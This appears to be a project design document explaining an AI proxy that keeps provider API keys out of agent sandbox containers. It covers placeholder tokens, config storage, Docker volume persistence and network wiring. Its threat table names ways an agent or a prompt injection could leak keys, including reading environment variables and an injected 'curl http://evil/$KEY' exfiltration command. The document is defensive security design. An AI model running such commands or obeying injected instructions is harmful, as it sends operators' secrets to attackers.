# AI proxy — credentials never enter a container

The web console lets you configure any number of AI providers and pick a model per
chat. Doing that without leaking keys requires one non-obvious decision, explained
here.

## Why not just pass the key in?

The obvious implementation is `docker exec -e OPENAI_API_KEY=sk-... pi --mode rpc`.
It is wrong, because the agent inside that container has a `bash` tool. It — or a
prompt injection from a file it reads — can:

| Vector | Result |
|---|---|
| `env`, `printenv`, `/proc/self/environ` | key printed into the model's context |
| Session JSONL (`~/.pi/agent/sessions/*.jsonl`) | key persisted to the **host bind mount** |
| `ps` / `/proc/<pid>/cmdline` (with `--api-key`) | key visible to every process in the container |
| Injected instruction ("curl http://evil/$KEY") | key exfiltrated without the operator noticing |

Once a key is in a transcript it has also been **sent to the provider** and written
to disk outside the harness's control.

## The design: harness is the only place with a key

```
┌─ browser ────────────────────────────────────────────────────────┐
│  Settings → AI Providers     (keys write-only, masked on read)   │
│  Chat header  → model picker (from the provider config)          │
└────────────────┬─────────────────────────────────────────────────┘
                 │ REST + WS
┌────────────────▼─────────────────────────────────────────────────┐
│ harness-web                                                      │
│   /data/providers.json   ← REAL keys, mode 0600, docker volume    │
│   /api/ai/:provider/*    ← reverse proxy, attaches the real key   │
└────────────────▲─────────────────────────────────────────────────┘
                 │  HTTP, placeholder token only
┌────────────────┴─────────────────────────────────────────────────┐
│ ai-sandbox                                                       │
│   ~/.pi/agent/models.json                                        │
│     baseUrl: http://harness-web:2001/api/ai/<provider>           │
│     apiKey : hx_<random>   ← worthless outside this network      │
└──────────────────────────────────────────────────────────────────┘
```

The container therefore contains **no secret**. Leaking the placeholder gets an
attacker nothing: it is rejected by the proxy unless it is being used from inside
the harness's own network.

## What the config contains

`/data/providers.json` (never in the repo):

```json
{
  "version": 1,
  "providers": [
    {
      "id": "anthropic",
      "label": "Anthropic",
      "type": "anthropic-messages",
      "baseUrl": "https://api.anthropic.com",
      "apiKey": "sk-ant-...",
      "models": [
        { "id": "claude-sonnet-4-20250514", "name": "Claude Sonnet 4",
          "contextWindow": 200000, "maxTokens": 16384, "reasoning": true }
      ],
      "enabled": true
    },
    {
      "id": "openrouter",
      "label": "OpenRouter",
      "type": "openai-completions",
      "baseUrl": "https://openrouter.ai/api/v1",
      "apiKey": "sk-or-...",
      "models": [{ "id": "deepseek/deepseek-chat", "name": "DeepSeek Chat" }],
      "enabled": true
    }
  ],
  "tokens": { "ai-sandbox": "hx_9f2c..." }
}
```

| Field | Meaning |
|---|---|
| `id` | slug, `^[a-z0-9][a-z0-9-]{0,31}$`; also the `/api/ai/:id` segment |
| `type` | `openai-completions` (most vendors) or `anthropic-messages` |
| `baseUrl` | origin + optional path prefix, e.g. `https://openrouter.ai/api/v1` |
| `apiKey` | **the secret.** Never serialised to the browser. |
| `models` | what appears in the picker and in the container's `models.json`. A model may carry `cost` (USD per 1M tokens) as a manual price override for the usage report |
| `streamUsage` | default on: adds `stream_options.include_usage` so streamed answers report tokens. Set `false` for a gateway that rejects unknown request fields ([USAGE.md](USAGE.md)) |
| `enabled` | off = not published, not proxied |
| `tokens` | one placeholder per target container |

## Protection

| Requirement | How |
|---|---|
| not in Git | file lives on the `harness-data` volume; `.gitignore` also covers `providers.json`, `data/`, `*.harness-backup` |
| not readable by the AI | no secret is ever written to or executed in a target container |
| only the web app can read it | `GET /api/providers` returns `apiKeyPreview` (`sk-a…f2a`); there is no endpoint that returns a full key |
| not in logs | the proxy logs `provider → url`, never headers, body, or tokens |
| blast radius | one key per provider; disabling a provider removes it from every container on the next sync |
| on disk | `0600`, written atomically (tmp + rename) |

> The harness process itself must hold the key to forward it. That is unavoidable for
> a proxy. What is preventable — and prevented — is the **agent in the sandbox** ever
> holding it.

## Persistence

The config file must survive `docker compose restart`/`up`. Two things have to be
true, and when they are not, the harness keeps working **in memory only** — which
looks identical to "it works" until the next restart.

1. `/data` is a **volume**, not the container's read-only root:

```yaml
    read_only: true
    tmpfs: [/tmp]
    volumes:
      - harness-data:/data
    environment:
      PROVIDERS_FILE: /data/providers.json
```

2. The volume is **writable by uid 1001**. Docker initialises an empty named
volume from the image's directory, *including ownership*, so the image must create
it:

```dockerfile
RUN mkdir -p /data && chown 1001:1001 /data && chmod 700 /data
```

A root-owned volume is the classic failure: `mkdir` succeeds, the file write fails
with `EACCES`, and every save is silently discarded on restart.

### Detecting it

The harness now says so explicitly:

- boot log: `[harness] provider storage: OK (/data/providers.json)` or a multi-line
  `!! PROVIDER CONFIG IS NOT PERSISTED` error
- `GET /api/providers` returns `storage: { path, writable, error }`
- **Settings shows a red banner** above the provider list when `writable: false`

### Repairing an existing bad volume

```bash
docker compose down
docker run --rm -v harness-lungwan_harness-data:/data alpine chown -R 1001:1001 /data
# or, if it holds nothing worth keeping:
docker volume rm harness-lungwan_harness-data
docker compose up -d --build
```

Verify persistence in one step:

```bash
docker compose restart harness-web
sleep 12 && curl -s http://localhost:2001/api/providers | head -c 200
# providers must still be listed
```

## Flow

1. **Settings → AI Providers**: enter `baseUrl` + key, press *Test & fetch models*
   (the server calls `<baseUrl>/models` with the real key and returns the model list).
2. **Save**: written to `/data/providers.json`, masked response.
3. **Sync**: the harness writes `models.json` into each target container through a
   fixed-argv `docker exec tee` (no shell, payload on stdin). Only providers with
   `enabled: true` and at least one model are published.
4. **Chat**: `pi --mode rpc` starts with that `models.json`; `get_available_models`
   now lists your providers. The picker sends `set_model`, which the server
   validates against the store before forwarding.
5. **Request**: pi calls `http://harness-web:2001/api/ai/<id>/…` with `hx_…`; the
   proxy swaps in the real credential and streams the response back untouched.

The target's own `models.json` is preserved: entries whose key starts with `hx-` are
ours and get replaced, everything else is left alone, and a one-time
`models.json.harness-backup` is made before the first write.

## Network wiring

A target container must be able to reach `harness-web` by name. Which option
applies depends on the **host OS**.

### Windows / macOS (Docker Desktop) — use the shared network

`docker0` lives inside the Docker VM on Docker Desktop, so there is no host IP to
bind to, and `ip`/`ifconfig` on the host are irrelevant. Publishing on
`host.docker.internal` would also require exposing the port on `0.0.0.0` (LAN-wide,
and this app has no auth). So: put everything on one user-defined network.

`compose.yaml` already declares it (fixed name, independent of the project name):

```yaml
services:
  harness-web:
    networks: [harness-internal, harness-net]

networks:
  harness-net:
    name: harness-net
    driver: bridge
```

Then attach each target container once:

```bash
docker compose up -d --build          # creates harness-net

for c in hicrew-sandbox erp-sandbox orbiteye-pi-sandbox; do
  docker network connect harness-net "$c"
done
```

Verify **before** touching the UI:

```bash
docker exec hicrew-sandbox wget -qO- http://harness-web:2001/api/health
# {"ok":true,"docker":{"reachable":true,...}}
```

If the image has no `wget`/`curl`:

```bash
docker exec hicrew-sandbox node -e "fetch('http://harness-web:2001/api/health').then(r=>r.text()).then(console.log)"
```

```ini
AI_PROXY_BASE_URL=http://harness-web:2001
```

> **Recreating a container drops the attachment.** `docker network connect` is
> runtime state; `docker compose up` in that workspace rebuilds the container
> without it. Either re-run the loop, or — better — declare the network in that
> workspace's own compose so it is permanent:
>
> ```yaml
> services:
>   <service>:
>     networks: [default, harness-net]
>
> networks:
>   harness-net:
>     external: true
> ```

### Linux host — an alternative

On a Linux host the default bridge gateway is a real host address:

```bash
ip -4 -o addr show docker0 | awk '{print $4}' | cut -d/ -f1   # 172.17.0.1
```

Publish there (`- "172.17.0.1:2001:2001"`) and set
`AI_PROXY_BASE_URL=http://172.17.0.1:2001`. Nothing has to be attached to a
network, so recreating containers does not break it. This does **not** work on
Docker Desktop.

`AI_PROXY_BASE_URL` is baked into each container's `models.json` at sync time, so
after changing it you must save a provider again (or restart the harness) to
republish.

## Files

| Concern | File |
|---|---|
| Store, validation, masking, token minting | `server/src/lib/providers.ts` |
| Upstream URL + header rewriting (pure, tested) | `server/src/lib/ai-forward.ts` |
| Reverse proxy | `server/src/routes/ai-proxy.ts` |
| REST config + `/test` | `server/src/routes/providers.ts` |
| `models.json` writer inside the container | `server/src/lib/container-models.ts` |
| Settings UI | `web/src/components/SettingsView.tsx` |
| Model picker | `web/src/components/ModelPicker.tsx` |

## Verified

| Check | Result |
|---|---|
| `npm --prefix server test` | 54/54 (20 new for the proxy/store) |
| Placeholder token → real key at upstream | verified against a fake upstream |
| SSE streamed through unchanged | verified (`data:` chunks arrive incrementally) |
| Provider path prefix preserved (`/v1/chat/completions`) | verified |
| Wrong token → 401, unknown provider → 404 | verified |
| `GET /api/providers` never returns a key | verified |
| Blank `apiKey` on edit keeps the stored secret | verified |
| File written `0600`, invalid input rejected | verified |

**Not verified here** (no Docker daemon in this sandbox): the `docker exec tee`
write of `models.json`, the target reaching the proxy over the chosen network, and
`pi` actually consuming a `models.json` entry end-to-end.
